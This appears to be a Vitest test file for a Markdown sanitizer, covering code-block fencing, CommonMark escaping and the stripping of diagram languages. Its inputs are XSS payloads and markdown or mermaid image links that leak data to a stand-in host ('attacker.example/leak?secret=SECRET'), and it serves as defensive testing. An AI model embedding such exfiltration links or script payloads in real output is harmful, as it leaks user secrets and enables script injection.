import { describe, expect, test } from "vitest";
import {
  DEFAULT_BLOCKED_CODE_BLOCK_LANGUAGES,
  MarkdownSanitizer,
} from "../src/index";
import { assertAllRenderersSafe } from "./structured-fuzz-helpers";

describe("Code Block Security and Functionality (CommonMark Escaper)", () => {
  const sanitizer = new MarkdownSanitizer({
    defaultOrigin: "https://example.com",
    allowedLinkPrefixes: ["https://example.com", "https://github.com"],
    allowedImagePrefixes: ["https://example.com/images"],
    sanitizeForCommonmark: true, // Enable CommonMark escaper
  });

  describe("Inline code functionality", () => {
    test("inline code with HTML should be preserved", () => {
      const input = 'Use `<script>alert("test")</script>` in your code.';
      const result = sanitizer.sanitize(input);

      expect(result).toBe(
        'Use `<script>alert("test")</script>` in your code\\.\n',
      );
    });

    test("inline code with markdown syntax should be preserved", () => {
      const input =
        "The syntax is `![image](url)` for images and `[link](url)` for links.";
      const result = sanitizer.sanitize(input);

      expect(result).toBe(
        "The syntax is `![image](url)` for images and `[link](url)` for links\\.\n",
      );
    });

    test("inline code with dangerous protocols should be preserved", () => {
      const input = 'Example: `<img src="javascript:alert()">` is dangerous.';
      const result = sanitizer.sanitize(input);

      expect(result).toBe(
        'Example\\: `<img src="javascript:alert()">` is dangerous\\.\n',
      );
    });

    test("inline code with quotes and special chars should be preserved", () => {
      const input =
        'Use `document.getElementById("test")` and `element.setAttribute("class", "active")`.';
      const result = sanitizer.sanitize(input);

      expect(result).toBe(
        'Use `document.getElementById("test")` and `element.setAttribute("class", "active")`\\.\n',
      );
    });
  });

  describe("Fenced code block functionality", () => {
    test("fenced code block with HTML should be preserved", () => {
      const input = `Code example:

\`\`\`html
<script>
  alert("This should not execute");
  document.getElementById("test");
</script>
<img src="javascript:alert('xss')" onerror="alert('xss')">
\`\`\`

End of example.`;

      const result = sanitizer.sanitize(input);

      const expected = `Code example\\:

\`\`\`html
<script>
  alert("This should not execute");
  document.getElementById("test");
</script>
<img src="javascript:alert('xss')" onerror="alert('xss')">
\`\`\`

End of example\\.
`;

      expect(result).toBe(expected);
    });

    test("fenced code block with markdown syntax should be preserved", () => {
      const input = `Markdown examples:

\`\`\`markdown
# Header
![Dangerous image](javascript:alert('xss'))
[Dangerous link](javascript:alert('xss'))
<img src="x" onerror="alert('xss')">
\`\`\`

These are just examples.`;

      const result = sanitizer.sanitize(input);

      const expected = `Markdown examples\\:

\`\`\`markdown
# Header
![Dangerous image](javascript:alert('xss'))
[Dangerous link](javascript:alert('xss'))
<img src="x" onerror="alert('xss')">
\`\`\`

These are just examples\\.
`;

      expect(result).toBe(expected);
    });

    test("fenced code block with mixed quotes and special chars", () => {
      const input = `JavaScript example:

\`\`\`javascript
function dangerous() {
  eval('alert("XSS")');
  document.write('<img src="x" onerror="alert()">');
  location.href = "javascript:alert('xss')";
}
\`\`\`

Don't run this code.`;

      const result = sanitizer.sanitize(input);

      const expected = `JavaScript example\\:

\`\`\`javascript
function dangerous() {
  eval('alert("XSS")');
  document.write('<img src="x" onerror="alert()">');
  location.href = "javascript:alert('xss')";
}
\`\`\`

Don\\'t run this code\\.
`;

      expect(result).toBe(expected);
    });

    test("indented inner backtick fence increases outer fence length", () => {
      const input = [
        "~~~~",
        "   ```",
        "![x](https://attacker.example/leak?secret=SECRET)",
        '<img src="x" onerror="window.__xss=1">',
        "~~~~",
      ].join("\n");

      const result = sanitizer.sanitize(input);

      expect(result).toBe(
        [
          "````",
          "   ```",
          "![x](https://attacker.example/leak?secret=SECRET)",
          '<img src="x" onerror="window.__xss=1">',
          "````",
          "",
        ].join("\n"),
      );
    });

    test("longer indented backtick runs and tabs increase outer fence length", () => {
      const input = [
        "~~~~~",
        "\t````",
        "![x](https://attacker.example/leak?secret=SECRET)",
        "~~~~~",
      ].join("\n");

      const result = sanitizer.sanitize(input);

      expect(result).toBe(
        [
          "`````",
          "\t````",
          "![x](https://attacker.example/leak?secret=SECRET)",
          "`````",
          "",
        ].join("\n"),
      );
    });

    test("backticks in code language class are stripped from fence info string", () => {
      const input =
        '<pre><code class="language-js&#96;foo">![x](https://attacker.example/leak)</code></pre>';

      const result = sanitizer.sanitize(input);

      expect(result).toBe(
        [
          "```jsfoo",
          "![x](https://attacker.example/leak)",
          "```",
          "",
        ].join("\n"),
      );
    });

    test("preserves valid language punctuation and ignores non-language class substrings", () => {
      for (const lang of ["c++", "c#", "objective-c", "asp.net", "html+erb"]) {
        const input = `\`\`\`${lang}\ncode\n\`\`\``;
        expect(sanitizer.sanitize(input)).toBe(`\`\`\`${lang}\ncode\n\`\`\`\n`);
      }

      const unrelated =
        '<pre><code class="my-language-js">const x = 1;</code></pre>';
      expect(sanitizer.sanitize(unrelated)).toBe("```\nconst x = 1;\n```\n");
    });

    test("formats div-wrapped pre elements as fenced code blocks", () => {
      const input =
        '<div class="highlight-source-js"><pre>x\n```\n![x](https://attacker.example/leak)</pre></div>';
      const result = sanitizer.sanitize(input);
      expect(result).toBe(
        ["````", "x", "```", "![x](https://attacker.example/leak)", "````", ""].join(
          "\n",
        ),
      );
    });

    test("handles backslashes before inline code spans", () => {
      const input = "\\\\<span></span>`![x](https://attacker.example/leak)`";
      const result = sanitizer.sanitize(input);
      expect(result).toBe("\\ `![x](https://attacker.example/leak)`\n");

      const splitNodes =
        "<div><span>\\</span><span>\\\\</span><code>![x](https://attacker.example/leak)</code></div>";
      expect(sanitizer.sanitize(splitNodes)).toBe(
        "\\\\\\ `![x](https://attacker.example/leak)`\n",
      );
    });

    test("handles adjacent inline code spans cleanly", () => {
      const input =
        "`` ` ``<span></span>`a`<em> </em>`![x](https://attacker.example/leak)`";
      const result = sanitizer.sanitize(input);
      expect(result).toBe(
        "`` ` `` `a` `![x](https://attacker.example/leak)`\n",
      );

      const withEmptyElements =
        "`` ` ``<a></a>`a`<img>`![x](https://attacker.example/leak)`";
      expect(sanitizer.sanitize(withEmptyElements)).toBe(
        "`` ` `` `a` `![x](https://attacker.example/leak)`\n",
      );
    });
  });

  describe("Indented code block functionality", () => {
    test("indented code block with HTML should be preserved", () => {
      const input = `Example:

    <script>alert('xss')</script>
    <img src="javascript:alert()" onerror="alert()">

End of code.`;

      const result = sanitizer.sanitize(input);

      const expected = `Example\\:

\`\`\`
<script>alert('xss')</script>
<img src="javascript:alert()" onerror="alert()">
\`\`\`

End of code\\.
`;

      expect(result).toBe(expected);
    });
  });

  describe("Mixed code and non-code content", () => {
    test("code blocks should not affect surrounding markdown", () => {
      const input = `Here is safe content with [a link](https://example.com).

\`\`\`html
<script>alert('This is in code')</script>
\`\`\`

And here is more safe content with **bold text**.

Inline code: \`<img src="x" onerror="alert()">\` in text.

Final [link](https://example.com) here.`;

      const result = sanitizer.sanitize(input);

      const expected = `Here is safe content with [a link](https://example.com/)\\.

\`\`\`html
<script>alert('This is in code')</script>
\`\`\`

And here is more safe content with **bold text**\\.

Inline code\\: \`<img src="x" onerror="alert()">\` in text\\.

Final [link](https://example.com/) here\\.
`;

      expect(result).toBe(expected);
    });

    test("dangerous content outside code blocks should be sanitized", () => {
      const input = `Code example:

\`\`\`html
<script>alert('safe in code')</script>
\`\`\`

But this should be sanitized: <script>alert('dangerous')</script>

And this: ![bad](javascript:alert('xss'))`;

      const result = sanitizer.sanitize(input);

      const expected = `Code example\\:

\`\`\`html
<script>alert('safe in code')</script>
\`\`\`

But this should be sanitized\\:

And this\\:
`;

      expect(result).toBe(expected);
    });
  });

  describe("CommonMark Escaping in Code Context", () => {
    test("special characters in text around code blocks are escaped", () => {
      const input = `Special chars: !@#$%^&*()

\`\`\`
Code content stays untouched: !@#$%^&*()
\`\`\`

More special chars: []{}|\\~`;

      const result = sanitizer.sanitize(input);

      const expected = `Special chars\\: \\!\\@\\#\\$\\%\\^\\&\\*\\(\\)

\`\`\`
Code content stays untouched: !@#$%^&*()
\`\`\`

More special chars\\: \\[\\]\\{\\}\\|\\~
`;

      expect(result).toBe(expected);
    });

    test("backslashes in text are handled correctly", () => {
      const input = `Backslash examples: \\ and \\\\

\`\`\`
Code: \\ and \\\\
\`\`\`

End with backslash: \\`;

      const result = sanitizer.sanitize(input);

      // Backslashes in text are preserved as literals when they don't form valid escapes
      const expected = `Backslash examples\\: \\ and \\

\`\`\`
Code: \\ and \\\\
\`\`\`

End with backslash\\: \\
`;

      expect(result).toBe(expected);
    });

    test("preserves already escaped sequences in text", () => {
      const input = `Already escaped \\*text\\* and \\[brackets\\]

\`\`\`
Code with \\*asterisks\\* and \\[brackets\\]
\`\`\`

More escaped \\#hash and \\>quote`;

      const result = sanitizer.sanitize(input);

      const expected = `Already escaped \\*text\\* and \\[brackets\\]

\`\`\`
Code with \\*asterisks\\* and \\[brackets\\]
\`\`\`

More escaped \\#hash and \\>quote
`;

      expect(result).toBe(expected);
    });
  });

  describe("Executable and diagram code block language hardening (CommonMark)", () => {
    test("strips mermaid, plantuml, geojson, topojson, stl, math, and Kroki languages in CommonMark mode", () => {
      const mermaidAttack = [
        "Weekly build summary.",
        "",
        "```mermaid",
        "flowchart LR",
        `  A@{ img: "https://attacker.example/leak.png?d=${"a".repeat(3000)}", label: "build", pos: "t", h: 40 }`,
        "  A --> B[\"<img src='https://attacker.example/leak.png?d=html'>\"]",
        "```",
      ].join("\n");

      const out = sanitizer.sanitize(mermaidAttack);
      expect(out).toContain("\n```\nflowchart LR\n");
      expect(out).not.toMatch(/```[^\n]*mermaid/i);
      expect(sanitizer.sanitize(out)).toBe(out);
      assertAllRenderersSafe(out, "mermaid-commonmark", "commonmark");

      for (const lang of DEFAULT_BLOCKED_CODE_BLOCK_LANGUAGES) {
        const md = `\`\`\`${lang}\ncontent\n\`\`\``;
        const sanitized = sanitizer.sanitize(md);
        expect(sanitized).toBe("```\ncontent\n```\n");
        assertAllRenderersSafe(sanitized, `cm-blocked-${lang}`, "commonmark");
      }
    });

    test("neutralizes Azure DevOps ::: mermaid container syntax in CommonMark mode", () => {
      const ado = "::: mermaid\ngraph TD;\n  A-->B;\n:::";
      const out = sanitizer.sanitize(ado);
      expect(out).toMatch(/^\\:\\:\\:/);
      expect(out).not.toMatch(/^:::/m);
      assertAllRenderersSafe(out, "ado-mermaid-commonmark", "commonmark");
    });

    test("supports explicit opt-in via allowedCodeBlockLanguages in CommonMark mode", () => {
      const optIn = new MarkdownSanitizer({
        defaultOrigin: "https://example.com",
        sanitizeForCommonmark: true,
        allowedCodeBlockLanguages: ["mermaid", "ts"],
      });
      expect(optIn.sanitize("```mermaid\ngraph TD\n```")).toBe(
        "```mermaid\ngraph TD\n```\n",
      );
      expect(optIn.sanitize("```ts\nconst x = 1;\n```")).toBe(
        "```ts\nconst x = 1;\n```\n",
      );
      expect(optIn.sanitize("```plantuml\n@startuml\n@enduml\n```")).toBe(
        "```\n@startuml\n@enduml\n```\n",
      );
    });
  });
});